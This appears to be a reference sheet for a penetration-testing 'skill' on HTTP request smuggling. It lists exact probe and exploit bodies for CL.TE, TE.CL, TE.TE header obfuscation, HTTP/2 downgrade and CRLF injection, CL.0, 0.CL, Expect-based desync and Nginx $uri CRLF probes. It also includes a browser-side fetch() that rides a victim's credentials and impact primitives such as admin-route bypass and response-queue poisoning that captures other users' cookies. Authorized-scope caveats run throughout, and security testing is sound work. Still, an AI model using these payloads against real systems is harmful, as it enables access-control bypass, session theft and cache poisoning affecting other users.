# HTTP Desync / Request Smuggling Arsenal — `godmode-request-smuggling`

Every detection probe and exploit body, per class, with the exact bytes and the response that confirms each. **Authorized scope only — desync is cross-user by nature; use the self-targeted PoCs and never leave a persistent primitive running on shared infra.** All bodies use `\r\n` line endings. In Burp Repeater disable "Update Content-Length", enable "Send over single connection", and for HTTP/2 use Inspector/raw mode. `SKILL.md` carries the curated subset + methodology.

Legend: `[CRLF]`=`\r\n`, `§`=marker you watch for in the *second* response.

Byte counts: every `Content-Length` and chunk size here matches the bytes shown (CRLF = 2 bytes; a body ends at the last visible character unless a blank line is shown). Recompute after any edit:

```bash
cl(){ python3 -c 'import sys,codecs; b=codecs.escape_decode(sys.argv[1])[0]; print(len(b), format(len(b),"x"))' "$1"; }
cl 'GET /admin HTTP/1.1\r\nFoo: bar'     # -> 29 1d   (decimal = Content-Length, hex = chunk size)
```

---

## 0. Pre-flight — is there anything to desync?

```bash
curl -sI https://target.example/ | grep -iE 'via|x-cache|cf-ray|x-served-by|age|server|x-amz-cf|x-akamai'
curl -sI --http2 https://target.example/ -o /dev/null -w 'ver=%{http_version}\n'   # HTTP/2 edge?
```
No two-tier chain, or HTTP/2 end-to-end upstream → class is mostly dead. A downgrade (`h2` client, `http/1.1` upstream) re-opens everything.

---

## 1. CL.TE (front-end Content-Length, back-end Transfer-Encoding)

Detection (hang = positive, repeat 3×):
```http
POST / HTTP/1.1
Host: target.example
Transfer-Encoding: chunked
Content-Length: 4

1
A
X
```
Front-end forwards CL=4 bytes `1\r\nA`; the back-end reads chunk `A` and waits for the next chunk line.

Exploit (prefix next request with `GET /admin`):
```http
POST / HTTP/1.1
Host: target.example
Content-Length: 30
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X: X
```
`0\r\n\r\n` (5) + `GET /admin HTTP/1.1\r\n` (21) + `X: X` (4) = 30.

## 2. TE.CL (front-end TE, back-end CL)

Prefer HTTP Request Smuggler's differential probe (manual timing can wedge the socket). Timing probe if you must:
```http
POST / HTTP/1.1
Host: target.example
Transfer-Encoding: chunked
Content-Length: 6

0

X
```
Front-end (TE) forwards only `0\r\n\r\n` (5 bytes); the back-end (CL=6) waits for the sixth byte. Exploit:
```http
POST / HTTP/1.1
Host: target.example
Content-Length: 4
Transfer-Encoding: chunked

41
GPOST / HTTP/1.1
Host: target.example
Content-Length: 15

x=1
0

```
> Chunk data `GPOST / HTTP/1.1[CRLF]Host: target.example[CRLF]Content-Length: 15[CRLF][CRLF]x=1` = 65 bytes = hex `41`, then `[CRLF]0[CRLF][CRLF]`. Back-end (CL=4) reads only `41[CRLF]`, queuing `GPOST...`. The inner CL=15 is intentionally longer than `x=1` so the next request's bytes are swallowed. (PortSwigger's lab version uses `5c` because it carries a `Content-Type` header instead of `Host`; the size always follows the bytes.)

## 3. TE.TE (both speak TE — obfuscate so one tier ignores it)

```text
Transfer-Encoding: chunked
Transfer-Encoding: x
---
Transfer-Encoding:[space]chunked
Transfer-Encoding:[tab]chunked
[space]Transfer-Encoding: chunked        (leading space / folded)
Transfer-Encoding
[space]: chunked                          (header-name split across lines)
Transfer-Encoding: chunked[CR]            (bare CR before LF)
Transfer-Encoding: chunked\x0b            (vertical tab / form feed)
Transfer-Encoding: "chunked"              (quoted value)
Transfer-Encoding: cHuNkEd                (case)
X: X[LF]Transfer-Encoding: chunked        (embedded newline smuggles the header)
Transfer-Encoding: chunk                  (partial / prefix)
Transfer-Encoding:chunked                 (no space)
```
> One obfuscation that one tier accepts and the other rejects collapses TE.TE → CL.TE or TE.CL.

## 4. HTTP/2 downgrade — H2.TE

Send as real HTTP/2; the edge ignores the body-framing header, the downgraded back-end honours it.
```
:method POST  :path /  :authority target.example
transfer-encoding: chunked

0

GET /admin HTTP/1.1
X: X
```

## 5. HTTP/2 downgrade — H2.CL

```
:method POST  :path /  :authority target.example
content-length: 0

GET /admin HTTP/1.1
X: X
```

## 6. HTTP/2 CRLF / header injection (downgrade stacks that don't strip CRLF)

```
# CRLF inside a header VALUE injects a whole header / framing on downgrade
foo: bar[CRLF]Transfer-Encoding: chunked
# CRLF inside a header NAME (some stacks)
foo[CRLF]Transfer-Encoding: chunked: x
# inject a full request line via the :path or a header value
:path  /x HTTP/1.1[CRLF]Host: target.example[CRLF]...
```

## 7. CL.0 (back-end ignores the body on this route; front-end forwards it)

Target body-ignoring routes: static files, redirects, `OPTIONS`, some 404/405 handlers.
```http
POST /static/style.css HTTP/1.1
Host: target.example
Content-Length: 29
Connection: keep-alive

GET /admin HTTP/1.1
Foo: bar
```
`GET /admin HTTP/1.1[CRLF]` (21) + `Foo: bar` (8) = 29.
> Second request on the socket gets the smuggled `GET /admin`.

## 8. 0.CL + early-response gadget (2025 desync endgame)

0.CL = front-end treats body as length 0, back-end reads the CL. Historically "unexploitable" until an **early-response gadget** (route that answers before reading the body) desyncs the socket.
```text
Gadgets that respond early:
  - large static asset (response starts before body consumed)
  - 301/302 redirect routes
  - 400/404/405 error handlers
  - reserved Windows/IIS device names: /con /nul /aux /prn /com1 /lpt1 (instant response)
Method: send the 0.CL probe against the gadget route; a premature response = socket desynced
        -> then confirm by converting to CL.0 (smuggle a line and read it back on req 2).
```

## 9. Expect-based desync (CVE-2025-32094 class)

```http
POST / HTTP/1.1
Host: target.example
Content-Length: 45
Expect: 100-continue

GET /admin HTTP/1.1
Host: target.example

```
21 + `Host: target.example[CRLF]` (22) + final `[CRLF]` (2) = 45.
Obfuscated / folded variants to try (the Akamai case: an HTTP/1.x `OPTIONS` request with `Expect: 100-continue` in obsolete line folding):
```text
Expect:[tab]100-continue
Expect: y 100-continue
Expect: 100-continue, 100-continue        (duplicate)
[space]Expect: 100-continue               (leading space / fold)
# pair with an OPTIONS-with-body request, which some tiers mis-forward
```

## 10. Client-side (browser-powered) desync

CL.0 on a cross-origin-reachable endpoint, triggered from the victim's own browser — no MITM.
```js
// attacker page; abuses the victim's connection pool
fetch('https://target.example/vuln-endpoint', {
  method: 'POST',
  body: 'GET /some-reflecting-path HTTP/1.1\r\nFoo: bar',
  mode: 'no-cors', credentials: 'include',
}).then(() => location = 'https://target.example/');
```
Report-grade PoC: reflect a benign marker you control (`§`) back to your own next request; do not steal real users' data.

## 11. Impact primitives (choose per scope)

```text
front-end auth bypass : smuggle GET /admin so back-end serves a front-end-blocked route
response-queue poison : desync responses by one -> next user gets your response, you get theirs
                        (captures their Cookie/CSRF) — CROSS-USER; only with approval + a window
request tunnelling    : smuggle a request whose body reflects captured headers (search field)
cache poisoning       : persist the injected response via godmode-web-cache-poisoning
```

## 12. Confirmation rule

```text
Timing to FIND it. Differential (self-targeted 404/405/§) to PROVE it. Never a live-user payload to "confirm".
HTTP Request Smuggler "confirmation" mode sends smuggle+normal on one socket and watches req 2 change.
```

## 13. Tooling

```bash
# Burp HTTP Request Smuggler (v3.0, 2025; 2026 BApp update adds the HTTP Terminator vectors and a
#   request-contamination check): Smuggle probe -> CL.TE/TE.CL/H2/0.CL/CL.0/Expect permutations
# Turbo Intruder: scripted single-connection send for custom bodies; "0cl-find-offset" script (2025);
#   MCP interface (2026, enable in settings)
# Param Miner: "protocol ruler" to measure front-end header rewriting (2026)
# crlf-powered-desync-scanner (Burp extension): https://github.com/t0xodile/crlf-powered-desync-scanner
# turtlesec-software/crlf-desyncs: nuclei templates + labs for the Nginx $uri CRLF class
# smuggler.py: python CL/TE permutation scanner
# h2csmuggler: HTTP/2 cleartext upgrade smuggling
# http1mustdie.com: summary and FAQ for the 2025 research (not a scanner)
```

## 14. 2026 triggers and probes

Sources: Kettle, "Meet the HTTP Terminator", 2026-08-05 (https://portswigger.net/research/can-ai-do-novel-security-research); Stacey and Righi, "CRLF-powered desync attacks", 2026-08-05 (https://portswigger.net/research/crlf-powered-desync-attacks).

```text
Duplicate matching Content-Length (CL.0 on some servers):
  POST / HTTP/1.1 | Host: target.example | Content-Length: 29 | Content-Length: 29 | [blank] | GET /admin HTTP/1.1[CRLF]Foo: bar
  tell: one clean request -> two responses; or your own follow-up request gets the /admin response
Request-side multipart/byteranges (CL.0 on several implementations):
  same shape with "Content-Type: multipart/byteranges" and one Content-Length; payload directly in the body
  (the paper found the variant with the payload after a boundary terminator worked nowhere)
HTTP/1.0 + Transfer-Encoding (chunked or gzip) -> CL.0 on some stacks (one case: F5 BIG-IP)
Status-line injection: malformed protocol token (paper: "COW<") echoed into the response status line
Range lead: multi-range Range header answered 200 instead of 206 -> possible cache confusion
Dangling-byte RQP: smuggled request one byte short -> back-end replies only when the next request lands.
  CROSS-USER. Describe it in the report; run it only in an approved window or on a staging mirror.
```

Nginx `$uri` CRLF class (vulnerable lines: `proxy_pass http://backend$uri;`, `return 302 https://example.com$uri;`). Inject into the path; the trailing ` HTTP/1.1` of the real request line lands in a dummy header:
```text
GET /%20HTTP/1.1%0d%0aTransfer-Encoding:%20x%0d%0aFoo:%20bar HTTP/1.1   -> 501 Not Implemented
GET /%20HTTP/1.1%0d%0aExpect:%20asdf%0d%0aX:%20x HTTP/1.1               -> 417 Expectation Failed (+ Connection: close)
GET /%20HTTP/13.37%0d%0aFoo:%20bar HTTP/1.1                            -> 505 HTTP Version Not Supported
GET /%20HTTP/1.1%0d%0aRandom_header:%20asdf%0d%0aFoo:%20bar HTTP/1.1     -> 200 (benign control: injection accepted)
```
A distinct 501/417/505 against a 200 baseline shows the injected line reached the upstream. Stop there for the report; the paper's CL.TE, request-splitting and RQP escalations are cross-user. The original probes wrap the span in Hackvertor `<@urlencode_all>` tags; the minimal encoding above decodes to the same bytes.
